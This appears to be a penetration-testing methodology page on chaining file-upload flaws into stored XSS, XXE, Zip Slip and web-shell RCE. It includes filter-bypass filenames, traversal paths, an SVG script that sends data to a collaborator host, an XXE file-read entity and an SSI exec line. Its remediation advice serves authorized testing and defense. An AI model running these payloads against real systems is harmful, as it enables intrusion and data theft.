# Chain 05 — File Upload → Parser / Handler Abuse → Web Shell / RCE

> **Chain class:** Attacker-controlled file → server-side parsing/execution → code execution → host compromise · **Typical severity:** High → Critical · **Related:** [vulns/11-file-upload.md](../vulns/11-file-upload.md) · [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md) · [vulns/10-ssti.md](../vulns/10-ssti.md) · [vulns/09-command-injection.md](../vulns/09-command-injection.md) · [vulns/12-deserialization.md](../vulns/12-deserialization.md)

---

## TL;DR

File upload bugs are rarely "upload a `.php` file and it runs" in modern apps. The reliable chains follow the file through the system and ask **where does the bytes get interpreted?**:

```text
Upload control (filename, content, content-type)
  ├─ Direct script execution: extension allowed/misconfigured handler (.php, .phtml, .jsp, .asp/aspx, .cgi)
  ├─ Extension/filter bypass: double ext (.php.jpg, .jpg.php), case (.pHp), trailing dot/space, null byte (old PHP), 
  │    .htaccess/.user.ini upload → redefines handler for images, semicolon/params, Unicode/overlong, MIME confusion
  ├─ Content validation bypass: magic bytes/polyglot (GIF89a + PHP/JSP), EXIF comment payload, SVG → XSS/XXE, 
  │    HTML/SVG served inline → stored XSS, XML-based office docs → XXE, ZIP → Zip Slip
  ├─ Path traversal in filename → write outside upload dir (webroot, cron, authorized_keys, .ssh, plugins/themes)
  ├─ Metadata/processing → SSRF (URL upload, image fetch), ImageMagick/command injection (ImageTragick, Ghostscript), 
  │    FFmpeg HLS/SSRF, LibreOffice/PDF → SSRF/file read, video parsers → memory corruption (rare)
  ├─ Parser/deserialization: Java serialized objects, PHP phar, .NET ViewState, YAML/XML, pickle → RCE gadgets ([12])
  ├─ Serving: uploaded HTML/SVG/JS on app origin → stored XSS → ATO ([02]); CSP/Content-Disposition/nosniff matters
  └─ Race window: temp file accessible / validation after write / antivirus scan window ([20])
```

The environment (web server/engine, framework upload handling, extension mapping, storage backend, permissions) decides the path. Minimum proof: harmless marker file confirming execution (e.g., `echo` of a fixed marker) or callback; do not leave webshells/backdoors, and never upload malware/real payloads on shared/production systems without explicit permission and cleanup.

> **Safety:** Uploading executable files to production can trigger AV/EDR, integrity monitoring, or affect other users. For bug bounty, prefer proof that does not leave execution capability: demonstrate bypass of validation + stored XSS/SVG/XXE, or use a harmless marker file and delete it if possible. For RCE proof, use a benign command (`id`/`whoami`/marker) and coordinate with the program. This repo avoids raw PHP webshell one-liners (endpoint AV quarantine); use base64/hex generation, built-in Kali webshell references, or benign marker payloads.

---

## 1. Preconditions and branches

| Branch | Needs | Notes |
|---|---|---|
| Direct script upload | Server executes uploaded extension (PHP/JSP/ASP/CGI) in upload dir | Rare in hardened apps, common in CTFs/legacy apps; check where files are served from |
| Extension filter bypass | Only blocks exact strings/blacklists | Double extension, case, trailing dot/space, `%00` (PHP < 5.3.4), alternate executable extensions (`.phtml`, `.php5`, `.phar`, `.pht`, `.shtml`, `.asa`, `.cer`, `.jspx`, `.ashx`, `.asmx`, `.cfm`) |
| `.htaccess` / `.user.ini` | Apache allows `.htaccess` uploads (or Nginx misconfig with PHP), or PHP-FPM `.user.ini` (`auto_prepend_file`) | Upload `.htaccess` setting `AddType application/x-httpd-php .jpg` then upload image-named script; `.user.ini` sets `auto_prepend_file` to uploaded file |
| Content/MIME filter bypass | Checks Content-Type header or first bytes/magic | Spoof `Content-Type: image/png`; polyglot with `GIF89a` or valid PNG header + payload in comment; for getimagesize checks use valid image with payload in EXIF/comment |
| SVG/HTML upload | Served inline (`Content-Type: image/svg+xml`/`text/html`) without attachment/nosniff/CSP sandbox | Stored XSS on app origin → ATO ([02 XSS chain](02-xss-to-account-takeover.md)); SVG can also carry XXE/external requests when rendered server-side |
| Archive upload | Extraction feature (ZIP/TAR) without path validation | Zip Slip arbitrary write → webroot script/config/cron; symlink entries; archive bomb (DoS; avoid) |
| Image/document processing | Server-side renderers/thumbnailers | ImageTragick (ImageMagick MVG delegate, Ghostscript), FFmpeg HLS/concat SSRF, LibreOffice macro/external refs, PDF generators with HTML/JS → SSRF/XXE/RCE (version-dependent, lab) |
| Document/parser format | Server accepts serialized/XML/YAML/office files | XXE ([07](../vulns/07-xxe.md)), deserialization ([12](../vulns/12-deserialization.md)), XSLT, formula injection |
| Filename traversal | Filename used in save path without sanitization | `../../webroot/x.php`, absolute paths, Windows `..\\`, encoded separators; write to cron/`authorized_keys`/plugins (authorized lab only) |
| Race conditions | Validation after write, temp file accessible, AV scan delay | Include/read temp file before deletion/move ([20](../vulns/20-race-conditions.md), [04 LFI chain](04-lfi-to-rce.md)) |

---

## 2. Chain map

```text
[1] Find upload surface(s): avatar, attachments, import (CSV/XML/ZIP), document converter, theme/plugin upload, 
    profile files, support tickets, API multipart, presigned URLs
        │
        ▼
[2] Understand the pipeline: where stored? what URL serves it? same origin? content-type? executed? processed? extracted?
        │
        ├─► [A] Served on app origin as HTML/SVG → stored XSS → ATO ([02])
        ├─► [B] Server-side parser: XML → XXE ([07]); serialized → deserialization ([12]); 
        │        image/PDF/FFmpeg → SSRF/RCE (version-dependent, lab)
        ├─► [C] Archive extraction → Zip Slip → write file → execute/include ([04])
        ├─► [D] Validation bypass → upload script-capable file → execute → RCE (lab/authorized)
        │        ├─ extension bypass / handler config / .htaccess / .user.ini
        │        ├─ content polyglot / MIME spoof
        │        └─ filename traversal to executable dir
        └─► [E] Race: temp file / scan window → access/execute before validation
```

---

## 3. Step-by-step

### 3.1 Map the upload pipeline

For every upload feature, determine:

1. **Request shape:** multipart form, raw body with filename, presigned S3 URL, chunked upload, URL import, base64 JSON field, archive import.
2. **Validation layers:** client-side (ignore), server MIME/ext/magic/content, image re-encoding, AV/ClamAV, sandbox, filename sanitization, size limits.
3. **Storage location & serving:** same origin `/uploads/...`? separate CDN/domain (no cookie, no same-origin XSS)? Content-Type from extension or sniffed? `Content-Disposition: attachment`? `X-Content-Type-Options: nosniff`? `Content-Security-Policy` on the file response?
4. **Post-processing:** thumbnails (ImageMagick/Ghostscript/FFmpeg), EXIF strip, PDF conversion, virus scan, archive extraction, metadata indexing, template/theme installation, CSV/XML import parsing.
5. **Execution possibility:** does the web server map any uploaded extension to a script engine? Is `.htaccess` allowed? Does a framework route `/uploads/*` to code? Is the upload dir under webroot with execute permissions?

### 3.2 Baseline benign proof

Upload a harmless file (e.g., `test.txt` with marker `upload-7f3a`). Find where it is stored/served (response URL, redirect, profile page, API). Fetch it and record headers:

```http
GET /uploads/2026/12/test-7f3a.txt HTTP/1.1
Host: $TARGET

HTTP/1.1 200 OK
Content-Type: text/plain
Content-Disposition: inline
X-Content-Type-Options: ... (if present)
```

The response headers decide whether stored XSS via HTML/SVG is viable and whether scripts could execute.

### 3.3 Test validation bypasses (non-destructive markers first)

Try uploading a *non-executable marker* with candidate filenames to see what passes validation and how the server stores/renames it. Observe the stored URL/name (response, profile page, `Location`):

```text
marker-7f3a.php.jpg
marker-7f3a.php%00.jpg          (old PHP only; usually rejected)
marker-7f3a.pHp
marker-7f3a.php.
marker-7f3a.php%20
marker-7f3a.php;.jpg
marker-7f3a.phtml / .php5 / .phar / .pht / .shtml / .jsp / .jspx / .asp / .aspx / .ashx / .cer
.htaccess                      (only if Apache and upload path; contains handler override)
.user.ini                      (PHP-FPM; auto_prepend_file)
marker-7f3a.jpg (Content-Type: text/html or image/png variations)
```

Test content checks:

- **Magic bytes:** `GIF89a` followed by arbitrary content; JPEG header + comment/EXIF with payload; PNG with payload in tEXt chunk or trailing bytes.
- **Image validation (`getimagesize`/PIL):** valid image with payload appended after image data or inside EXIF comment. If server re-encodes images (strips metadata and reconstructs pixels), appended payloads are destroyed — look for other paths (SVG, document formats, archive).
- **MIME from client:** change `Content-Type` in multipart part; see if server trusts it.
- **Filename sanitization:** unicode, trailing dots/spaces, case, URL-encoded chars, semicolons, `..` and slashes.

### 3.4 Stored XSS via upload (same-origin HTML/SVG)

If files are served inline on the app origin without `Content-Disposition: attachment` and without forcing a safe content type:

1. Upload a valid SVG with a benign script marker (or HTML file if extension allowed and served as `text/html`):
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg>
   ```
   or `<svg><script>fetch('https://$COLLAB/x?o='+location.origin)</script></svg>`.
2. Open the uploaded file URL; check whether the script executes on the app's origin (`location.origin` matches target). If served from a separate sandbox/CDN domain with `Content-Disposition: attachment`, XSS is likely not possible.
3. Impact: stored XSS in victim context → sessions/CSRF/actions ([02](02-xss-to-account-takeover.md)). Severity depends on who views the file (e.g., support avatars, public profile) and origin privileges.
4. SVG can also cause **XXE** when processed server-side (thumbnail/convert) — see [vulns/07-xxe.md](../vulns/07-xxe.md).

### 3.5 XXE via uploaded XML/SVG/office

If the server parses uploaded XML (SVG, DOCX/XLSX = ZIP with XML, SOAP, SVG, RSS, config import) with external entity resolution enabled:

- Upload an XML/SVG with an external entity pointing to a **your controlled host** (`$COLLAB`) to confirm out-of-band entity resolution, or to a harmless local file (`/etc/hostname`) reflected in metadata/thumbnail/error output.
- Full XXE payloads and blind/OOB/file-read chains in [vulns/07-xxe.md](../vulns/07-xxe.md) and [payloads/xxe.md](../payloads/xxe.md). XXE → metadata → cloud: [01](01-ssrf-to-cloud.md).
- DOCX/XLSX: unzip, edit `word/document.xml` or `[Content_Types].xml` to add `<!DOCTYPE ... [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>` and `&xxe;` in text; re-zip; upload; observe output (lab). Modern parsers often disable DTDs; test.

### 3.6 Archive extraction (Zip Slip / symlink)

If an import feature extracts ZIP/TAR:

1. Craft an archive containing a benign marker file with a traversal path (e.g., `../../uploads/slip-7f3a.txt`) or absolute path. In a lab, first try writing into a harmless accessible location; check whether the file lands outside the extraction dir.
2. If arbitrary write works, chain to: overwrite templates/plugins/config, write into webroot script dir → RCE, write cron/authorized_keys (lab/authorized only), symlink entries (TAR) pointing to sensitive files.
3. Also test ZIP with HTML/SVG inside for stored XSS, XML declarations inside for XXE, and huge compression ratios (avoid DoS on production).

### 3.7 Filename traversal write

Upload with filename containing traversal:

```text
filename="../../webroot/shell-7f3a.php"
filename="..\\..\\webroot\\shell-7f3a.asp"
filename="/var/www/html/uploads/../../shell-7f3a.php"
filename="%2e%2e%2f%2e%2e%2fwebroot%2fmarker.txt"
filename="....//....//webroot/marker.txt"
```

Watch where the file is actually stored/served. If the framework uses `path.join(uploadDir, filename)` without sanitizing basename, traversal may write outside upload dir. Only write harmless markers in labs/authorized scopes; don't overwrite existing app files.

### 3.8 Direct execution / handler abuse (lab or explicit RCE scope)

1. **Extension blacklist bypass:** upload a file with an executable extension the server maps to a script engine:
   - PHP: `.php`, `.phtml`, `.php3`, `.php4`, `.php5`, `.php7`, `.phar`, `.pht`, `.phps`, `.inc` (depending on Apache/Nginx/PHP-FPM config); `.htaccess` with `AddType application/x-httpd-php .jpg` + uploaded `shell.jpg`; `.user.ini` with `auto_prepend_file=shell.jpg`.
   - ASP.NET: `.aspx`, `.ashx`, `.asmx`, `.cer`, `.asa`, `.asp` (IIS handler mappings); `web.config` upload with handler override (IIS).
   - Java: `.jsp`, `.jspx`, `.jsw`, `.jsv`, `.jspf`; Tomcat may execute JSP in subdirectories; check manager/upload features.
   - Others: `.cgi`, `.pl`, `.py` (CGI), `.shtml` (SSI `<!--#exec cmd="id" -->`), `.svg` with script when served inline (not OS RCE).
2. **If a file is executable, prove with a harmless marker:**
   - PHP benign proof: a file that outputs a fixed marker or calls `php_uname()`/`whoami()` (generate with base64 to avoid raw webshell patterns and AV; see [payloads/command-injection.md](../payloads/command-injection.md) and [vulns/11-file-upload.md](../vulns/11-file-upload.md) for generation commands). Prefer a one-line marker (`echo "UPLOAD-RCE-7f3a";`) over interactive webshells; remove the file immediately after proving execution (or report inability to delete via app).
   - JSP benign proof: `<%= "UPLOAD-RCE-7f3a" %>` (no command execution; shows JSP compilation).
   - ASPX benign proof: `<%= "UPLOAD-RCE-7f3a" %>`.
3. **Persistence:** do not leave webshells/backdoors; delete uploaded artifacts via UI/API or use a marker-only file and inform the owner; note cleanup in the report.

### 3.9 Processing-based chains (SSRF/RCE via image/video/PDF)

These are version- and library-specific; verify in a lab with the exact software:

- **URL upload / remote image fetch:** SSRF → metadata/cloud ([01](01-ssrf-to-cloud.md)), internal services, `file://` if supported.
- **ImageMagick:** historical vulnerabilities in delegates (ImageTragick MVG `<image>`/`fill url(...)` → delegate command execution/Ghostscript), policy.xml may block in modern installs; test with harmless callbacks first (`https://$COLLAB/img`).
- **FFmpeg:** concat/HLS/m3u8 features can read local files or make HTTP requests (SSRF/file read); some formats historical RCE (lab).
- **Ghostscript / PDF tools:** PostScript/PDF with file read/command exec (sandbox flags `-dSAFER` matter; lab).
- **LibreOffice / document converters:** external references, macros (usually disabled), SSRF.
- **SVG processors / XML:** XXE/SSRF/file read ([07](../vulns/07-xxe.md)).
- **Antivirus / scanner feedback:** errors reveal server software versions and scan results; race window before quarantine ([20](../vulns/20-race-conditions.md)).

### 3.10 Race and temp file windows

- If an upload validation response is delayed or temp paths are predictable, test including/reading the temp file before deletion/move ([04](04-lfi-to-rce.md), [20](../vulns/20-race-conditions.md)).
- Antivirus scan delay: if uploaded files are briefly accessible before quarantine, harmless marker could prove window (don't upload actual malware; use EICAR only in labs with permission — even EICAR can trigger alerts; coordinate).

---

## 4. Evidence standard and safety

- **Validation bypass proof:** exact multipart request (raw), stored file URL/filename, response headers showing storage, and behavior (content-type, execution marker, XSS callback).
- **Stored XSS:** uploaded file URL, browser/callback proof of script execution on app origin, victim context (who views the file), CSP/headers relevant.
- **XXE:** raw uploaded file (base64/hex or described), request, response or OOB callback evidence, file content redacted.
- **RCE:** minimal marker output (no command output of sensitive data), exact file/path, timestamp, cleanup confirmation. Do not include interactive shells/backdoors/persistence.
- **Safety:** never overwrite existing files; don't upload destructive payloads; avoid DoS (archive bombs, huge files); use own accounts/test instances for stored XSS; coordinate before RCE proof on production; clean artifacts immediately.
- **Severity:** stored XSS on app origin = High/Critical (depends on victim role); XXE/SSRF = High/Critical depending on access; arbitrary write/RCE = Critical; validation bypass alone with only harmless file storage may be Low/Medium unless impact proven.

---

## 5. Obstacles and bypasses

| Obstacle | Options (authorized scope only) |
|---|---|
| Extension blacklist | Alternate executable extensions per engine; case/trailing dot/space; double extension; `.htaccess`/`.user.ini`/`web.config`; null byte (old); MIME/extension mismatch; semicolon params; Unicode dots (`．`, `。`) |
| MIME/Content-Type validation from client | Spoof header; polyglot magic bytes; valid image with payload appended/EXIF; if server re-encodes images, look at SVG/XML/archives/other formats |
| Magic byte check on first bytes | GIF89a/PNG/JPEG polyglot; payload after valid image data; EXIF comment; for PHP include, code placed after valid image bytes still may execute if no `__halt_compiler` issues (PHP treats non-PHP bytes as output unless `short_open_tag` etc.; test lab) |
| `getimagesize()` check | Polyglot valid image + PHP code in comment/trailing bytes; if server re-encodes/resizes, output loses payload → other chain |
| Server-side re-encoding/metadata stripping | SVG (may be sanitized but sometimes processed), PDF/doc formats, archives, filename traversal, race |
| Upload dir outside webroot / non-executable | Filename traversal to executable dir (if path control); `.htaccess` can't affect other dirs; use include/LFI chain ([04](04-lfi-to-rce.md)) — upload file in non-exec dir then include via LFI/phar; `user.ini` only if in same dir hierarchy |
| Uploaded files on separate domain/CDN | Stored XSS doesn't hit cookies/app origin; but CDN/origin confusion, CORS misconfig ([vulns/05-cors.md](../vulns/05-cors.md)), SVG loaded as `<object>`/`<iframe>` on app origin may still execute in its own origin (not app origin); assess cookies/cross-origin; upload file XXE/processing still works |
| Antivirus blocks payloads | Benign marker script (echo string) instead of webshell/exec one-liner; base64/hex encoded payloads; upload during scan race (lab only); AV may quarantine and break app — prefer non-executable impact proof |
| WAF blocks extensions/content | Encoding, case, double extension, alternative text encoding (UTF-16/UTF-7 for XML/HTML), multipart boundary tricks, filename truncation, chunked upload; [bypass/00](../bypass/00-waf-filter-bypass.md), [bypass/01](../bypass/01-encoding-and-parsers.md) |
| Presigned URL upload (S3/GCS) | Direct upload bypasses app validation; file served from bucket/CDN; try HTML/SVG content-type spoofing, bucket public read, filename tricks in object key, overwrite other objects if key controllable; scope: bucket must be in scope |
| Content-Disposition attachment | Inline XSS blocked, but some browsers/contexts sniff; check `nosniff`, CSP; attacker can still chain via XXE/processing/filename |
| Server-side image sanitization with safe output | Only pixel data preserved; payload must be in executable content (polyglot) or target another endpoint that includes uploaded file (LFI → [04](04-lfi-to-rce.md)); check graph/EXIF parser bugs |

---

## 6. Remediation

### Upload handling

1. **Allowlist file types** by business need; validate **content** (magic bytes + decoder + re-encode images), not trusting filename or client Content-Type. Reject unknown types; limit size/count/dimensions.
2. **Never execute uploaded content:** store outside webroot or in object storage with separate domain; serve via handler with safe `Content-Type`, `Content-Disposition: attachment` (for non-inline formats), `X-Content-Type-Options: nosniff`, restrictive CSP (`sandbox` / `default-src 'none'`), `Cross-Origin-Resource-Policy: same-site` where relevant. Don't serve user uploads from the main application origin where possible.
3. **Generate new filenames** server-side (UUID + validated extension); ignore user-supplied path components (`basename`, strip separators). Store metadata in DB, not filenames.
4. **Disable handler execution in upload dirs:** web server config: no PHP/JSP/ASP/CGI in uploads; disable `.htaccess` (`AllowOverride None`) and `.user.ini` handling in upload dirs; separate origin/CDN.
5. **Archive extraction:** extract with safe library, reject absolute paths and `..` (canonicalize and verify target within destination), reject symlinks; limit extracted size/file count (zip bomb protections).
6. **Server-side processors:** run in sandboxed containers with no network/credentials; restrict ImageMagick policy (disable delegates/coders like MVG/MSL/EPHEMERAL/HTTPS unless needed, set resource limits), Ghostscript `-dSAFER`, FFmpeg protocols allowlist (disable `file`, `http`, `concat` for user files), LibreOffice sandbox; patch libraries.
7. **XML/deserialization parsers:** disable DTD/external entities, use safe loaders, allowlist classes ([07](../vulns/07-xxe.md), [12](../vulns/12-deserialization.md)); don't deserialize untrusted native objects (use JSON/safe formats).
8. **Malware scanning** as defense-in-depth (not sole control), quarantine before serving, race-free validation flow (write to private temp, validate, move atomically).
9. **Quota/rate limits**, per-user quotas, audit logs, alert on executable extensions/traversal attempts.

### Defense in depth

- Keep web server, framework, image/PDF/video processors patched; remove unused handlers/extensions; least-privilege service user; read-only containers; egress restrictions; WAF for common webshell patterns (not a substitute).
- Monitor downloads/serving of uploads, unexpected process execution from upload dirs, AV hits, file writes to cron/authorized_keys/webroot outside deploy pipeline.
- Security tests: upload fuzzing, polyglot/magic checks, handler tests, archive traversal tests, processing sandbox tests in CI.

---

## 7. Checklist

- [ ] Enumerated all upload/import surfaces (avatars, docs, CSV/XML/ZIP, themes/plugins, API multipart, URL import, presigned URL)
- [ ] Mapped validation pipeline and where files are stored/served; recorded response headers (Content-Type, Content-Disposition, nosniff, CSP, origin)
- [ ] Tested filename edge cases (case, double extension, trailing dot/space, encoded traversal, alternate executable extensions for the stack)
- [ ] Tested content-type spoof, magic bytes/polyglot, valid image with payload, SVG/HTML inline serving
- [ ] Tested stored XSS on app origin with benign marker/callback; assessed CSP/origin/cookie scope
- [ ] Tested server-side parsers: XXE via XML/SVG/office, archive extraction traversal, image/PDF/video processing SSRF/RCE only in labs/explicit scope
- [ ] Tested `.htaccess`/`.user.ini`/`web.config` upload only where Apache/IIS/PHP-FPM config permits; documented impact
- [ ] For RCE proof: benign marker only, no webshell/persistence; cleaned up uploaded artifacts; noted cleanup in report
- [ ] Did not upload destructive/DoS content; respected AV/rate limits; used own accounts/labs
- [ ] Report includes raw request, stored path/URL, execution/XXE/XSS evidence, impact, cleanup, and layered remediation

---

## 8. References

- [vulns/11-file-upload.md](../vulns/11-file-upload.md), [vulns/07-xxe.md](../vulns/07-xxe.md), [vulns/12-deserialization.md](../vulns/12-deserialization.md), [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md)
- [chains/02-xss-to-account-takeover.md](02-xss-to-account-takeover.md), [chains/04-lfi-to-rce.md](04-lfi-to-rce.md), [chains/01-ssrf-to-cloud.md](01-ssrf-to-cloud.md)
- PortSwigger Web Security Academy file upload labs (remote code execution via web shell upload, bypass content-type/extension filters, polyglot, upload + LFI); XXE labs.
- PayloadsAllTheThings — File Upload, Upload Insecure Files; HackTricks — File Upload, Upload bypass; OWASP File Upload Cheat Sheet, Unrestricted File Upload guidance; CWE-434, CWE-22, CWE-611.
- PHP manual on `auto_prepend_file`/`.user.ini`; Apache `AddType`/`AllowOverride`; IIS handler mappings; ImageMagick security policy (ImageTragick write-ups); FFmpeg protocol allowlist docs.

**Next chain:** [06 Smuggling → cache poison](06-request-smuggling-to-cache-poison.md) · [00 Chain engineering](00-chain-engineering.md) · [Checklist: web app](../checklists/web-app.md)
